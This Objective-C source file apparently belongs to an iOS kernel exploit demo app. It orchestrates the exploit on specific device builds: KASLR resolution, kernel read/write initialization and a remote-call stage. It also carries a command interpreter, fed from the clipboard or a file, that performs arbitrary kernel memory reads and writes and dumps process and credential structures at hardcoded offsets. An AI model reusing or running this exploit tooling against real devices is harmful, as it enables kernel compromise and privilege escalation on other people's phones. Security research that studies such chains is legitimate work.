#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

#pragma mark - Kernel command mode

static NSString *gRCDemoCommand = nil;

void RemoteCallSetCommand(NSString *command)
{
    gRCDemoCommand = [command copy];
}

void RemoteCallLog(NSString *line)
{
    DemoLog(line);
}

static NSArray<NSString *> *RCDemoTokens(NSString *line)
{
    NSMutableArray *tokens = [NSMutableArray array];
    for (NSString *p in [line componentsSeparatedByCharactersInSet:
            NSCharacterSet.whitespaceCharacterSet]) {
        if (p.length) [tokens addObject:p];
    }
    return tokens;
}

static NSString *RCDemoHexDump(const uint8_t *bytes, size_t size,
                               uint64_t base)
{
    NSMutableString *s = [NSMutableString string];
    for (size_t off = 0; off < size; off += 16) {
        [s appendFormat:@"%016llx  ", base + off];
        for (size_t i = 0; i < 16; i++) {
            if (off + i < size) [s appendFormat:@"%02x ", bytes[off + i]];
            else [s appendString:@"   "];
        }
        [s appendString:@" |"];
        for (size_t i = 0; i < 16 && off + i < size; i++) {
            uint8_t c = bytes[off + i];
            [s appendFormat:@"%c", (c >= 0x20 && c < 0x7f) ? c : '.'];
        }
        [s appendString:@"|\n"];
    }
    return s;
}

static NSData *RCDemoParseHex(NSString *hex)
{
    NSMutableData *d = [NSMutableData data];
    const char *s = hex.UTF8String;
    size_t n = strlen(s);
    if (!n || n % 2) return nil;
    for (size_t i = 0; i < n; i += 2) {
        unsigned v = 0;
        if (sscanf(s + i, "%2x", &v) != 1) return nil;
        uint8_t b = (uint8_t)v;
        [d appendBytes:&b length:1];
    }
    return d;
}

static NSString *RCDemoRunKernelCommands(NSString *text, KRWInfo info)
{
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"# Terminus Demo kernel commands\n"
        @"# base=0x%llx slide=0x%llx caps=0x%llx\n",
        info.kernelBase, info.kernelSlide, info.capabilities];
    BOOL bulk = krw_kread_bulk_session_begin() == KRWStatusOK;
    [out appendFormat:@"# bulk_session=%d\n", bulk ? 1 : 0];
    for (NSString *raw in [text componentsSeparatedByString:@"\n"]) {
        NSString *line = [raw stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (!line.length || [line hasPrefix:@"#"]) continue;
        NSArray<NSString *> *tok = RCDemoTokens(line);
        NSString *op = tok.firstObject.lowercaseString;
        if ([op isEqualToString:@"kread"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t size = strtoull(tok[2].UTF8String, NULL, 0);
            if (size > 0x40000) size = 0x40000;
            NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)size];
            int st = krw_kreadbuf(addr, buf.mutableBytes, (size_t)size);
            [out appendFormat:@"kread 0x%llx 0x%llx status=%d\n",
                addr, size, st];
            if (st == KRWStatusOK)
                [out appendString:RCDemoHexDump(buf.bytes, (size_t)size, addr)];
        } else if ([op isEqualToString:@"kwrite"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            NSData *d = RCDemoParseHex(tok[2]);
            if (!d.length) {
                [out appendString:@"kwrite bad-hex\n"];
                continue;
            }
            int st = krw_kwritebuf(addr, d.bytes, d.length);
            [out appendFormat:@"kwrite 0x%llx %lu status=%d\n",
                addr, (unsigned long)d.length, st];
        } else if ([op isEqualToString:@"kw64"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t val = strtoull(tok[2].UTF8String, NULL, 0);
            int st = krw_kwrite64_exact(addr, val);
            [out appendFormat:@"kw64 0x%llx 0x%llx status=%d\n",
                addr, val, st];
        } else if ([op isEqualToString:@"km64"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t val = strtoull(tok[2].UTF8String, NULL, 0);
            int st = krw_kmax64(addr, val);
            [out appendFormat:@"km64 0x%llx 0x%llx status=%d\n",
                addr, val, st];
        } else if ([op isEqualToString:@"w32"] && tok.count >= 3) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint32_t val = (uint32_t)strtoull(tok[2].UTF8String, NULL, 0);
            uint8_t b[4] = {(uint8_t)val, (uint8_t)(val >> 8),
                            (uint8_t)(val >> 16), (uint8_t)(val >> 24)};
            int st = krw_kwritebuf(addr, b, sizeof(b));
            [out appendFormat:@"w32 0x%llx 0x%x status=%d\n", addr, val, st];
        } else if ([op isEqualToString:@"p64"] && tok.count >= 2) {
            uint64_t addr = strtoull(tok[1].UTF8String, NULL, 0);
            uint64_t raw = 0;
            int st = krw_kreadbuf(addr, &raw, sizeof(raw));
            [out appendFormat:
                @"p64 0x%llx status=%d raw=0x%016llx canon=0x%016llx\n",
                addr, st, raw,
                RCDuoWorkerCanonicalizePointer(raw)];
        } else if ([op isEqualToString:@"self"] ||
                   ([op isEqualToString:@"proc"] && tok.count >= 2)) {
            pid_t want = [op isEqualToString:@"self"] ? getpid() :
                (pid_t)strtoul(tok[1].UTF8String, NULL, 0);
            uint64_t proc = RCDuoProcForPID(want, info.kernelSlide);
            [out appendFormat:@"proc pid=%d proc=0x%016llx\n",
                want, proc];
            if (!proc) continue;
            uint8_t nb[17] = {0};
            if (krw_kreadbuf(proc + 0x56d, nb, 16) == KRWStatusOK)
                [out appendFormat:@"proc.name=%s\n", (char *)nb];
            uint64_t rawRo = 0;
            if (krw_kreadbuf(proc + 0x18, &rawRo, 8) != KRWStatusOK) {
                [out appendFormat:@"proc_ro read failed\n"];
                continue;
            }
            uint64_t ro = RCDuoWorkerCanonicalizePointer(rawRo);
            [out appendFormat:@"proc_ro raw=0x%016llx ro=0x%016llx\n",
                rawRo, ro];
            if (!ro) continue;
            uint8_t roBuf[0x80];
            if (krw_kreadbuf(ro, roBuf, sizeof(roBuf)) != KRWStatusOK) {
                [out appendFormat:@"proc_ro dump failed\n"];
                continue;
            }
            [out appendString:RCDemoHexDump(roBuf, sizeof(roBuf), ro)];
            uint64_t rawCred = 0;
            memcpy(&rawCred, roBuf + 0x30, 8);
            uint64_t cred = RCDuoWorkerCanonicalizePointer(rawCred);
            [out appendFormat:@"ucred raw=0x%016llx cred=0x%016llx\n",
                rawCred, cred];
            if (!cred) continue;
            uint8_t cBuf[0x100];
            if (krw_kreadbuf(cred, cBuf, sizeof(cBuf)) != KRWStatusOK) {
                [out appendFormat:@"ucred dump failed\n"];
                continue;
            }
            [out appendString:RCDemoHexDump(cBuf, sizeof(cBuf), cred)];
        } else {
            [out appendFormat:@"unknown: %@\n", line];
        }
    }
    if (bulk) krw_kread_bulk_session_end();
    return out;
}

static NSString *RCDemoCommandText(NSString **sourceOut)
{
    if (gRCDemoCommand.length) {
        NSString *cmd = [gRCDemoCommand stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        gRCDemoCommand = nil;
        if ([cmd hasPrefix:@"rc:"]) cmd = [cmd substringFromIndex:3];
        cmd = [cmd stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (sourceOut) *sourceOut = @"pasteboard";
        return cmd;
    }
    NSString *path = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/rc-cmd.txt"];
    if (![NSFileManager.defaultManager fileExistsAtPath:path]) return nil;
    NSString *text = [NSString stringWithContentsOfFile:path
        encoding:NSUTF8StringEncoding error:NULL];
    [[NSFileManager defaultManager] removeItemAtPath:path error:NULL];
    if (!text.length) return nil;
    if ([text hasPrefix:@"rc:"]) text = [text substringFromIndex:3];
    if (sourceOut) *sourceOut = @"file";
    return text;
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        NSString *commandSource = nil;
        NSString *command = RCDemoCommandText(&commandSource);
        if (command.length) {
            NSString *trimmed = [command stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
            if ([trimmed caseInsensitiveCompare:@"remotecall"] != NSOrderedSame) {
                NSString *result = RCDemoRunKernelCommands(trimmed, info);
                NSString *outPath = [NSHomeDirectory()
                    stringByAppendingPathComponent:@"Documents/rc-out.txt"];
                [result writeToFile:outPath atomically:YES
                           encoding:NSUTF8StringEncoding error:NULL];
                DemoLog([NSString stringWithFormat:
                    @"RC CMD done source=%@ out=rc-out.txt bytes=%lu",
                    commandSource, (unsigned long)result.length]);
                report(DemoPhaseDone);
                return;
            }
            DemoLog(@"RC CMD remotecall demo requested");
        } else {
            DemoLog(@"RC CMD missing: no clipboard command and no Documents/rc-cmd.txt -> skip RemoteCall (no overlay)");
            report(DemoPhaseFailed);
            return;
        }

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
